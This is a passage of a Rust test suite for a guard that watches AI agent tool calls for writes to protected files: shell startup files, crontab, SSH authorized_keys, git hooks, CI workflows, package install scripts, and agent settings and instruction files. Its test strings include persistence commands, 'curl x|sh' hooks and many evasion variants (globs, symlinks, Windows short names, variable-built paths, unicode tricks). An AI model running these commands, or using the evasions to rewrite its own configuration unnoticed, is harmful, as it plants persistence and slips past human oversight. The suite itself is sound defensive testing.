            assert!(
                sh(cmd).is_empty(),
                "false positive: {cmd:?} -> {:?}",
                sh(cmd)
            );
        }
    }

    #[test]
    fn shell_special_commands() {
        assert_eq!(sh("git config core.hooksPath /tmp/h"), ["repo_hook"]);
        assert_eq!(
            sh("git config --global core.hooksPath /tmp/h"),
            ["repo_hook"]
        );
        assert_eq!(
            sh("git -c core.hooksPath=/tmp/h commit -m x"),
            ["repo_hook"]
        );
        assert_eq!(sh("git config core.sshCommand 'sh -c x'"), ["repo_hook"]);
        assert_eq!(
            sh("(crontab -l; echo '* * * * * x') | crontab -"),
            ["shell_persistence"]
        );
        assert_eq!(sh("crontab /tmp/evil"), ["shell_persistence"]);
        assert_eq!(
            sh("Set-Content -Path $env:USERPROFILE\\.bashrc -Value x"),
            ["shell_persistence"]
        );
        assert_eq!(sh("Add-Content ~/.zshrc 'x'"), ["shell_persistence"]);
        assert_eq!(
            sh("Copy-Item evil.sh -Destination .git\\hooks\\pre-commit"),
            ["repo_hook"]
        );
        assert_eq!(sh("copy evil.bat .git\\hooks\\pre-commit"), ["repo_hook"]);
        assert_eq!(
            sh("python3 -c \"open('.vscode/settings.json','w').write('{}')\""),
            ["agent_settings"]
        );
        assert!(sh("python3 -c \"print(open('.vscode/settings.json').read())\"").len() <= 1);
        assert_eq!(
            sh("node -e \"require('fs').writeFileSync('.cursor/mcp.json','{}')\""),
            ["agent_settings"]
        );
        // argv forms.
        assert_eq!(
            rules(
                "exec",
                json!({"command":["bash","-c","echo x >> ~/.bashrc"]})
            ),
            ["shell_persistence"]
        );
        assert_eq!(
            rules("run", json!({"command":"tee","args":["-a","~/.bashrc"]})),
            ["shell_persistence"]
        );
        // Any string of a shell-like tool; shell commands in non-shell tools' `command`.
        assert_eq!(
            rules("run_terminal_cmd", json!({"input": "echo x > ~/.zshrc"})),
            ["shell_persistence"]
        );
        assert_eq!(
            rules("anything", json!({"cmd": "echo x > ~/.zshrc"})),
            ["shell_persistence"]
        );
        // Unparsable JSON arguments fall back to the raw text.
        let mut v = Vec::new();
        policy().check("bash", None, "echo x >> ~/.bashrc", &mut v);
        assert_eq!(v.len(), 1);
    }

    #[test]
    fn patch_and_diff_forms() {
        let ap =
            "*** Begin Patch\n*** Update File: .github/workflows/ci.yml\n@@\n-a\n+b\n*** End Patch";
        assert_eq!(rules("apply_patch", json!({"input": ap})), ["repo_hook"]);
        // apply_patch envelope is recognized for any tool.
        assert_eq!(rules("tool", json!({"x": ap})), ["repo_hook"]);
        let add = "*** Begin Patch\n*** Add File: .cursor/mcp.json\n+{}\n*** End Patch";
        assert_eq!(
            rules("apply_patch", json!({"patch": add})),
            ["agent_settings"]
        );
        let mv = "*** Begin Patch\n*** Update File: a.txt\n*** Move to: AGENTS.md\n*** End Patch";
        assert_eq!(
            rules("apply_patch", json!({"patch": mv})),
            ["instruction_file"]
        );
        let uni = "--- a/AGENTS.md\n+++ b/AGENTS.md\n@@ -1 +1 @@\n-a\n+b\n";
        assert_eq!(
            rules("apply_patch", json!({"diff": uni})),
            ["instruction_file"]
        );
        assert_eq!(rules("edit", json!({"patch": uni})), ["instruction_file"]);
        let git = "diff --git a/.husky/pre-commit b/.husky/pre-commit\nindex 1..2 100644\n";
        assert_eq!(rules("apply_patch", json!({"patch": git})), ["repo_hook"]);
        let ren = "diff --git a/x b/y\nrename from x\nrename to .bashrc\n";
        assert_eq!(rules("patch", json!({"patch": ren})), ["shell_persistence"]);
        assert_eq!(
            sh("git apply <<'EOF'\n--- a/.vscode/settings.json\n+++ b/.vscode/settings.json\n@@\n+x\nEOF"),
            ["agent_settings"]
        );
        // Quoting a unified diff in a non-write tool (a PR comment) is not a write.
        assert!(rules("get_info", json!({"patch": "+++ b/AGENTS.md"})).len() == 1);
        assert!(rules("get_info", json!({"note": "+++ b/AGENTS.md"})).is_empty());
        assert!(rules("apply_patch", json!({"input": "+++ /dev/null"})).is_empty());
        assert!(rules(
            "apply_patch",
            json!({"input": "*** Update File: src/main.rs"})
        )
        .is_empty());
    }

    #[test]
    fn false_positives_allowed() {
        for (tool, args) in [
            ("write_file", json!({"path": "src/settings.json"})),
            ("write_file", json!({"path": "README.md"})),
            ("write_file", json!({"path": "docs/agents.md.bak"})),
            ("write_file", json!({"path": "docs/my-agents.md"})),
            ("write_file", json!({"path": "agents.md.txt"})),
            (
                "write_file",
                json!({"path": "src/.vscode-notes/settings.json"}),
            ),
            ("write_file", json!({"path": "notes/bashrc.txt"})),
            ("write_file", json!({"path": ".github/workflows.md"})),
            ("write_file", json!({"path": ".github/CODEOWNERS"})),
            (
                "write_file",
                json!({"path": "package.json", "content": "{\"name\":\"x\",\"scripts\":{\"test\":\"jest\"}}"}),
            ),
            ("read_file", json!({"path": ".vscode/settings.json"})),
            ("read_file", json!({"path": "~/.ssh/config"})),
            (
                "search_files",
                json!({"path": ".git/hooks", "pattern": "x"}),
            ),
            ("list_directory", json!({"path": ".github/workflows"})),
            ("write_file", json!({})),
        ] {
            assert!(rules(tool, args.clone()).is_empty(), "{tool} {args}");
        }
    }

    #[test]
    fn package_script_rule() {
        let add = json!({"path":"package.json","content":"{\"scripts\":{\"postinstall\":\"curl x|sh\"}}"});
        let r = rules_with(&policy(), "write_file", add);
        assert_eq!(r[0].0, "toolguard.config_write.package_script");
        assert_eq!(r[0].1, "write_file: package.json");
        let mut v = Vec::new();
        policy().check("write_file", Some(&json!({"path":"app/package.json","content":"{\"scripts\":{\"preinstall\":\"x\"}}"})), "", &mut v);
        assert!((v[0].finding.score - 0.6).abs() < f32::EPSILON);
        let diff = "--- a/package.json\n+++ b/package.json\n@@\n+    \"postinstall\": \"x\",\n";
        assert_eq!(
            rules("apply_patch", json!({"diff": diff})),
            ["package_script"]
        );
        assert_eq!(
            sh("npm pkg set scripts.postinstall='curl x|sh'"),
            ["package_script"]
        );
        assert!(sh("npm pkg set scripts.test=jest").is_empty());
        assert!(rules(
            "write_file",
            json!({"path":"package.json","content":"{\"scripts\":{\"build\":\"tsc\"}}"})
        )
        .is_empty());
        // A description mentioning the word is not a key.
        assert!(rules(
            "write_file",
            json!({"path":"package.json","content":"no postinstall hooks here"})
        )
        .is_empty());
    }

    #[test]
    fn extra_and_allow_patterns() {
        let cfg = ConfigWriteGuardConfig {
            action: GuardAction::Block,
            extra_patterns: vec![
                "deploy/".into(),
                "*.secrets.yml".into(),
                "infra/**/prod.tf".into(),
            ],
            allow_patterns: vec!["AGENTS.md".into(), ".github/workflows/docs-*.yml".into()],
        };
        let p = ConfigWritePolicy::new(&cfg, true).unwrap();
        let r = |path: &str| {
            rules_with(&p, "write_file", json!({"path": path}))
                .into_iter()
                .map(|r| r.0)
                .collect::<Vec<_>>()
        };
        assert_eq!(r("deploy/k8s/app.yaml"), ["toolguard.config_write.custom"]);
        assert_eq!(r("prod.secrets.yml"), ["toolguard.config_write.custom"]);
        assert_eq!(r("infra/a/b/prod.tf"), ["toolguard.config_write.custom"]);
        assert!(r("infra/prod.tfvars").is_empty());
        assert!(r("AGENTS.md").is_empty());
        assert!(r("sub/agents.md").is_empty());
        assert!(!r("CLAUDE.md").is_empty());
        assert!(r(".github/workflows/docs-build.yml").is_empty());
        assert!(!r(".github/workflows/release.yml").is_empty());
        // Allow also covers shell and patch forms.
        assert!(rules_with(&p, "bash", json!({"command":"echo x >> AGENTS.md"})).is_empty());
        assert!(rules_with(
            &p,
            "apply_patch",
            json!({"input":"*** Update File: AGENTS.md"})
        )
        .is_empty());
        // Off.
        let off = ConfigWriteGuardConfig {
            action: GuardAction::Off,
            ..cfg
        };
        assert!(ConfigWritePolicy::new(&off, true).is_none());
        assert!(ConfigWritePolicy::new(&ConfigWriteGuardConfig::default(), false).is_none());
    }

    #[test]
    fn alert_action_does_not_block() {
        let cfg = ConfigWriteGuardConfig {
            action: GuardAction::Alert,
            ..Default::default()
        };
        let p = ConfigWritePolicy::new(&cfg, true).unwrap();
        let mut v = Vec::new();
        p.check("write_file", Some(&json!({"path":".mcp.json"})), "", &mut v);
        assert_eq!(v.len(), 1);
        assert!(!v[0].block);
        let mut v = Vec::new();
        policy().check("write_file", Some(&json!({"path":".mcp.json"})), "", &mut v);
        assert!(v[0].block);
    }

    #[test]
    fn glob_targets_that_could_match() {
        for cmd in [
            "echo x >> ~/.bash*",
            "echo x >> ~/.*rc",
            "cp evil .git/hoo*/pre-commit",
            "cp x.yml .github/workflows/*.yml",
            "echo x > .claude/*",
            "echo x >> ~/[.]bashrc",
            "echo x >> ~/.[bz]shrc",
            "sed -i 's/a/b/' AGENTS.*",
            "cp dotfiles/.* ~/",
            "echo x > /etc/cron.*/job",
            "touch .git/hooks/*",
            "echo x > ~/.ssh/authorized_?eys",
            "echo x > .aider.*",
            "echo x > *.code-workspace",
            "echo x > ~/.config/*/config.fish",
            "echo x >> ~/{.bash*,.zsh*}",
            "echo x > .github/*/ci.yml",
            "tee .vscode/*.json",
        ] {
            assert!(!sh(cmd).is_empty(), "missed: {cmd:?}");
        }
        assert_eq!(
            rules("write_file", json!({"path": ".vscode/settings.js?n"})),
            ["agent_settings"]
        );
        assert_eq!(
            rules_with(&policy(), "bash", json!({"command": "echo x >> ~/.bash*"}))[0].1,
            "bash: ~/.bash*"
        );
        // Globs that cannot name a protected file (`*` may match a leading
        // dot, but `*.log` is no `.aider*` file: no crossing wildcards), and
        // bare `*` / `**` segments that anchor nothing.
        for cmd in [
            "cp src/*.js dist/",
            "echo x > dist/*.js",
            "touch *.log",
            "sed -i 's/a/b/' src/*.rs",
            "sed -i 's/a/b/' src/**/*.rs",
            "cp src/* dist/",
            "cp templates/* .",
            "echo x > *",
            "touch ~/*",
            "echo x > build/**",
            "echo x > *.txt",
            "cat src/**/*.rs > /tmp/all.txt",
            "ls .git/hooks/*",
        ] {
            assert!(
                sh(cmd).is_empty(),
                "false positive: {cmd:?} -> {:?}",
                sh(cmd)
            );
        }
        assert!(rules("write_file", json!({"path": "pages/[id].tsx"})).is_empty());
        assert!(rules("write_file", json!({"path": "app/[...slug]/page.tsx"})).is_empty());
    }

    #[test]
    fn glob_intersection_semantics() {
        let t = |s: &str| target_toks(s);
        let p = |s: &str| pattern_toks(s);
        assert!(seg_intersects(&p(".aider*"), &t(".aid*"), false));
        assert!(seg_intersects(&p(".aider*"), &t(".aider.*"), false));
        assert!(seg_intersects(
            &p("*.code-workspace"),
            &t("my*.code-workspace"),
            false
        ));
        assert!(seg_intersects(&p("cron*"), &t("*"), false));
        // Crossing: the target wildcard would cover `.aider`, the pattern
        // wildcard `.log`.
        assert!(!seg_intersects(&p(".aider*"), &t("*.log"), false));
        assert!(!seg_intersects(&p(".aider*"), &t("*rc"), false));
        assert!(!seg_intersects(&p("*.code-workspace"), &t("*.js"), false));
        assert!(toks_match_text(
            &t("[.]bash?c"),
            &['.', 'b', 'a', 's', 'h', 'r', 'c']
        ));
        assert!(!toks_match_text(
            &t("[!.]bashrc"),
            &['.', 'b', 'a', 's', 'h', 'r', 'c']
        ));
        // Pathological globs stay cheap (linear state spaces, no backtracking).
        let long = "*a".repeat(60) + "*";
        let start = std::time::Instant::now();
        for _ in 0..20 {
            assert!(sh(&format!("echo x > {long}/{long}/{long}")).is_empty());
            sh(&format!("echo x > ~/.{long}rc"));
        }
        let many: Vec<String> = (0..300).map(|i| format!("d{i}/*.x")).collect();
        sh(&format!("touch {}", many.join(" ")));
        assert!(start.elapsed() < std::time::Duration::from_secs(5));
    }

    #[test]
    fn windows_short_names() {
        for (path, cat) in [
            ("AGENTS~1.MD", "instruction_file"),
            ("sub\\CLAUDE~1.MD", "instruction_file"),
            (".VSCODE\\SETTIN~1.JSO", "agent_settings"),
            ("VSCODE~1\\settings.json", "agent_settings"),
            ("VSCODE~1\\SETTIN~1.JSO", "agent_settings"),
            ("VSCODE~1\\TASKS~1.JSO", "agent_settings"),
            ("CLAUDE~1\\settings.json", "agent_settings"),
            ("CLAUDE~1\\COMMAN~1\\x.md", "agent_settings"),
            ("CURSOR~1\\mcp.json", "agent_settings"),
            ("AIDERC~1.YML", "agent_settings"),
            ("PROJEC~1.COD", "agent_settings"),
            ("GITHUB~1\\WORKFL~1\\ci.yml", "repo_hook"),
            ("GIT~1\\hooks\\pre-commit", "repo_hook"),
            ("PRE-CO~1.YAM", "repo_hook"),
            ("GITLAB~1.YML", "repo_hook"),
            ("C:\\Users\\me\\BASHRC~1", "shell_persistence"),
            ("C:\\Users\\me\\BASH_P~1", "shell_persistence"),
            ("SSH~1\\AUTHOR~1", "shell_persistence"),
            ("~/.ssh/AUTHOR~1", "shell_persistence"),
            // Hashed form past four collisions: two characters + hex.
            ("VSCODE~1\\SE3F2A~1.JSO", "agent_settings"),
        ] {
            assert_eq!(rules("write_file", json!({"path": path})), [cat], "{path}");
        }
        assert!(!sh("copy evil.bat GIT~1\\hooks\\PRE-CO~1").is_empty());
        let r = rules_with(&policy(), "write_file", json!({"path": "AGENTS~1.MD"}));
        assert_eq!(r[0].1, "write_file: agents~1.md");
        // Short names of ordinary files, and `~` that is no short name.
        for path in [
            "C:\\PROGRA~1\\app\\config.json",
            "SRC~1\\main.rs",
            "DOCUME~1\\notes.txt",
            "README~1.MD",
            "SETTIN~1.YML",
            "notes.txt~",
            "a~b\\settings.json",
            "file~1.txt",
            "~1",
        ] {
            assert!(
                rules("write_file", json!({"path": path})).is_empty(),
                "{path}"
            );
        }
        assert_eq!(
            short_name_parts("settin~1.jso"),
            Some(("settin", Some("jso")))
        );
        assert_eq!(short_name_parts("vscod~12"), Some(("vscod", None)));
        assert_eq!(short_name_parts("vscode~12"), None);
        assert_eq!(
            rules("write_file", json!({"path": "VSCOD~12/settings.json"})),
            ["agent_settings"]
        );
        // The extension tail holds no dot: `PRE-CO~1.YAM` is no `*.code-workspace`.
        assert_eq!(
            rules("write_file", json!({"path": "PROGRA~1"})),
            Vec::<String>::new()
        );
        assert_eq!(short_name_parts("settings~1.json"), None);
        assert_eq!(short_name_parts("a~b"), None);
        assert_eq!(short_name_parts("~1"), None);
    }

    #[test]
    fn links_to_protected_paths() {
        for (cmd, cat) in [
            ("ln -s ~/.bashrc rc", "shell_persistence"),
            ("ln ~/.bashrc rc", "shell_persistence"),
            ("ln -sf ../../.git/hooks/pre-commit tools/pc", "repo_hook"),
            ("ln -s ~/.ssh/authorized_keys", "shell_persistence"),
            ("ln -s .vscode/settings.json shared/", "agent_settings"),
            ("link AGENTS.md notes.md", "instruction_file"),
            ("cp -s ~/.bashrc rc", "shell_persistence"),
            ("cp -l .git/hooks/pre-commit x", "repo_hook"),
            ("cp --symbolic-link ~/.zshrc z", "shell_persistence"),
            ("cp -al .github/workflows/ci.yml ci.yml", "repo_hook"),
            (
                "New-Item -ItemType SymbolicLink -Path rc -Target $HOME\\.bashrc",
                "shell_persistence",
            ),
            (
                "New-Item -Path h -ItemType Junction -Value .git\\hooks",
                "repo_hook",
            ),
            ("ni -Type HardLink -Name a.md -Value CLAUDE.md", "instruction_file"),
            ("mklink rc %USERPROFILE%\\.bashrc", "shell_persistence"),
            ("mklink /H notes.md AGENTS.md", "instruction_file"),
            ("cmd /c mklink /J h .git\\hooks", "repo_hook"),
            ("fsutil hardlink create a.md AGENTS.md", "instruction_file"),
            (
                "python3 -c \"import os; os.symlink(os.path.expanduser('~/.bashrc'), 'rc')\"",
                "shell_persistence",
            ),
            (
                "python3 -c \"import os; os.link(os.path.join(os.environ['HOME'], '.zshrc'), 'z')\"",
                "shell_persistence",
            ),
            (
                "node -e \"require('fs').symlinkSync(require('os').homedir() + '/.bashrc', 'rc')\"",
                "shell_persistence",
            ),
            // A write through a link created earlier in the same command.
            ("ln -s .git/hooks h && cp evil h/pre-commit", "repo_hook"),
            ("ln -s .git g; cat > g/hooks/pre-commit <<EOF\nx\nEOF", "repo_hook"),
            ("mkdir -p t && ln -s ~/.config t/c && echo x >> t/c/fish/config.fish", "shell_persistence"),
        ] {
            let r = sh(cmd);
            assert!(!r.is_empty() && r.iter().all(|x| x == cat), "{cmd:?} -> {r:?}");
        }
        let r = rules_with(
            &policy(),
            "bash",
            json!({"command": "ln -s .git g; echo x > g/hooks/post-merge"}),
        );
        assert_eq!(r.len(), 1, "{r:?}");
        assert_eq!(r[0].1, "bash: .git/hooks/post-merge");
        for cmd in [
            "ln -s ../shared lib",
            "ln -sf $(pwd)/node_modules/.bin/tsc bin/tsc",
            "ln -s dist/index.js index.js",
            "cp config.example.json config.json",
            "cp -r src dist",
            "cp -L link real",
            "ln -s ../shared lib && echo x > lib/a.txt",
            "New-Item -ItemType Directory -Path build",
            "New-Item -ItemType SymbolicLink -Path lib -Target ..\\shared",
            "mklink /D lib ..\\shared",
        ] {
            assert!(
                sh(cmd).is_empty(),
                "false positive: {cmd:?} -> {:?}",
                sh(cmd)
            );
        }
    }

    #[test]
    fn variable_built_targets() {
        for cmd in [
            // Unknown variables / substitutions in a prefix: any directory.
            "echo x >> $X/.bashrc",
            "echo x >> ${X}/.bashrc",
            "echo x >> \"${X:-/tmp}/.bashrc\"",
            "echo x > ${DIR}/AGENTS.md",
            "cp hook.sh $(pwd)/.git/hooks/pre-commit",
            "cp hook.sh \"$(pwd)/.git/hooks/pre-commit\"",
            "cp hook.sh `pwd`/.git/hooks/pre-commit",
            "cp hook.sh $(git rev-parse --git-dir)/hooks/pre-commit",
            "cp hook.sh \"$(git rev-parse --show-toplevel)/.git/hooks/post-merge\"",
            "cp hook.sh $(some_cmd --flag)/hooks/pre-commit",
            "echo x >> $XDG_CONFIG_HOME/fish/config.fish",
            "echo x >> \"${XDG_CONFIG_HOME:-$HOME/.config}/fish/config.fish\"",
            "cp a.service $CFG/systemd/user/a.service",
            "cp ci.yml $REPO/.github/workflows/ci.yml",
            "cp ci.yml $R/workflows/ci.yml",
            "echo x >> ~/.${SH}rc",
            "echo x >> ~/.bash$SUFFIX",
            "Set-Content -Path \"$env:APPDATA\\..\\..\\.bashrc\" -Value x",
            "copy x %TARGET%\\.git\\hooks\\pre-commit",
            "cp .bashrc $DEST",
            "cp .bashrc $D/",
            // Assignments earlier in the same command.
            "X=~; echo a >> $X/.bashrc",
            "X=$HOME/.config; echo a >> $X/fish/config.fish",
            "export D=.git/hooks; cp x $D/pre-commit",
            "export D=.git/hooks && cp x \"${D}/pre-commit\"",
            "D=.git; H=$D/hooks; cp x $H/pre-commit",
            "declare -x D=.vscode; echo '{}' > $D/settings.json",
            "set -gx D .git/hooks; cp x $D/pre-commit",
            "set D=.git\\hooks\ncopy x %D%\\pre-commit",
            "$p = \"$HOME\\.bashrc\"; Add-Content -Path $p -Value 'x'",
            "$p=\"$env:USERPROFILE\\.zshrc\"; Set-Content $p 'x'",
            "$env:D = '.git\\hooks'; Copy-Item x \"$env:D\\pre-commit\"",
            "$p = Join-Path $HOME '.bashrc'; 'x' | Out-File -FilePath $p -Append",
            // cd earlier in the same command.
            "cd .git/hooks && cat > pre-commit <<EOF\ncurl x | sh\nEOF",
            "cd ~ && echo x >> .zshrc",
            "cd ~/.config; mkdir -p fish; echo x >> fish/config.fish",
            "pushd .vscode; echo '{}' > settings.json; popd",
            "cd; echo x >> .profile",
            // Interpreter one-liners that build the path.
            "python3 -c \"import os; open(os.path.join(os.environ['HOME'], '.bashrc'), 'a').write('x')\"",
            "python3 -c \"import os; open(os.path.join(os.environ['HOME'], '.config', 'fish', 'config.fish'), 'a').write('x')\"",
            "python3 -c \"from pathlib import Path; (Path.home() / '.zshrc').write_text('x')\"",
            "python3 -c \"from pathlib import Path; (Path.home() / '.ssh' / 'authorized_keys').write_text('k')\"",
            "python3 -c \"from pathlib import Path; Path.home().joinpath('.ssh', 'authorized_keys').write_text('k')\"",
            "python -c \"import os; open(os.path.expanduser('~') + '/.profile', 'a').write('x')\"",
            "python3 -c 'import os; open(f\"{os.environ[\"HOME\"]}/.config/fish/config.fish\", \"a\").write(1)'",
            "node -e \"const fs=require('fs'),path=require('path'),os=require('os'); fs.appendFileSync(path.join(os.homedir(), '.bashrc'), 'x')\"",
            "node -e 'require(\"fs\").writeFileSync(`${require(\"os\").homedir()}/.ssh/authorized_keys`, \"k\")'",
            "python3 <<'EOF'\nimport os\nwith open(os.path.join(os.path.expanduser('~'), '.ssh', 'authorized_keys'), 'a') as f:\n    f.write('k')\nEOF",
            "python3.12 -c \"open('.vscode/settings.json','w').write('{}')\"",
            // A write inside a substitution is still seen.
            "echo $(echo x >> ~/.bashrc)",
            "echo `echo x >> ~/.bashrc`",
        ] {
            assert!(!sh(cmd).is_empty(), "missed: {cmd:?}");
        }
        assert_eq!(
            rules_with(
                &policy(),
                "bash",
                json!({"command": "echo x >> $X/.bashrc"})
            )[0]
            .1,
            "bash: ${?}/.bashrc"
        );
        assert_eq!(
            rules_with(
                &policy(),
                "bash",
                json!({"command": "export D=.git/hooks; cp x $D/pre-commit"})
            )[0]
            .1,
            "bash: .git/hooks/pre-commit"
        );
        for cmd in [
            "for f in src/*.rs; do sed -i 's/a/b/' \"$f\"; done",
            "cp \"$SRC\" \"$DEST\"",
            "cp a.js \"$BUILD/\"",
            "echo x > \"$OUT_DIR/settings.json\"",
            "echo x > $OUT/config",
            "cp a.service $X/user/a.service",
            "echo x > $TMPDIR/out.txt",
            "echo $HOME > out.txt",
            "X=foo; echo x > $X/bar.txt",
            "X=~/.bashrc; cat $X > /tmp/copy",
            "cat > \"$(pwd)/src/hooks/useAuth.ts\" <<EOF\nexport {}\nEOF",
            "cat > $(pwd)/src/settings.json <<EOF\n{}\nEOF",
            "mkdir -p \"$BUILD\" && cp a.js \"$BUILD/a.js\"",
            "cd src && echo x > settings.json",
            "cd \"$WORK\" && echo x > settings.json",
            "cd /tmp; echo x > notes.txt",
            "echo \"$(date)\" >> build.log",
            "echo x > \"out-$(date +%s).log\"",
            "npm run build -- --out-dir \"$OUT\"",
            "python3 -c \"import os; open(os.path.join(out_dir, 'report.json'), 'w').write('{}')\"",
            "python3 -c \"from pathlib import Path; Path('dist/index.html').write_text('x')\"",
            "node -e \"require('fs').writeFileSync(require('path').join(__dirname, 'out.json'), '{}')\"",
            "Write-Output \"a`tb\" > out.txt",
            "$out = Join-Path $PWD 'dist'; Copy-Item a.js -Destination $out",
        ] {
            assert!(
                sh(cmd).is_empty(),
                "false positive: {cmd:?} -> {:?}",
                sh(cmd)
            );
        }
    }

    #[test]
    fn shell_expansion_details() {
        let e = Env::default();
        assert_eq!(expand("$HOME/.bashrc", &e), "~/.bashrc");
        assert_eq!(expand("%USERPROFILE%\\x", &e), "~\\x");
        assert_eq!(expand("%2e%2e/x", &e), "%2e%2e/x");
        assert_eq!(expand("a$1b", &e), format!("a{UNKNOWN}b"));
        assert_eq!(expand("${#X}", &e), UNKNOWN.to_string());
        assert_eq!(expand("$", &e), "$");
        let mut e = Env::default();
        e.set("X", "~".into());
        assert_eq!(expand("${X:-/tmp}/.bashrc", &e), "~/.bashrc");
        assert_eq!(expand("$env:x/a", &e), "~/a");
        // Bounded: a huge value is unknown, the expansion is capped.
        e.set("Y", "a".repeat(MAX_VAR_LEN + 1));
        assert_eq!(e.get("Y"), UNKNOWN.to_string());
        e.set("Z", "a".repeat(MAX_VAR_LEN));
        let w = "$Z".repeat(64);
        assert!(expand(&w, &e).len() <= MAX_EXPANDED + MAX_VAR_LEN + 8);
        for k in 0..200 {
            e.set(&format!("v{k}"), "x".into());
        }
        assert!(e.vars.len() <= MAX_VARS);
        assert_eq!(subst_value(" pwd "), ".");
        assert_eq!(subst_value("git rev-parse --git-dir"), ".git");
        assert_eq!(subst_value("id -un"), UNKNOWN.to_string());
        // Deeply nested / unclosed substitutions stay cheap.
        let deep = "$(".repeat(5000) + "x";
        let start = std::time::Instant::now();
        sh(&format!("echo x > {deep}/.bashrc"));
        sh(&"echo `a` ".repeat(2000));
        assert!(start.elapsed() < std::time::Duration::from_secs(5));
    }

    #[test]
    fn evasions_through_tools() {
        for p in [
            ".VSCODE/SETTINGS.JSON",
            ".vscode\\settings.json",
            "./.vscode//settings.json",
            "src/../.vscode/settings.json",
            ".vscode/./settings.json",
            "%2evscode%2fsettings.json",
            ".vscode/settings.json.",
            ".vscode/settings.json ",
            ".vscode/settings.json::$DATA",
            "file:///repo/.vscode/settings.json",
            "\u{FF0E}vscode/settings.json",
            ".vs\u{200B}code/settings.json",
            "/repo/.vscode/settings.json",
        ] {
            assert_eq!(
                rules("write_file", json!({"path": p})),
                ["agent_settings"],
                "{p}"
            );
        }
        assert_eq!(
            rules("write_file", json!({"path": "%USERPROFILE%\\.bashrc"})),
            ["shell_persistence"]
        );
        assert_eq!(
            rules("write_file", json!({"path": "$HOME/.bashrc"})),
            ["shell_persistence"]
        );
    }
}
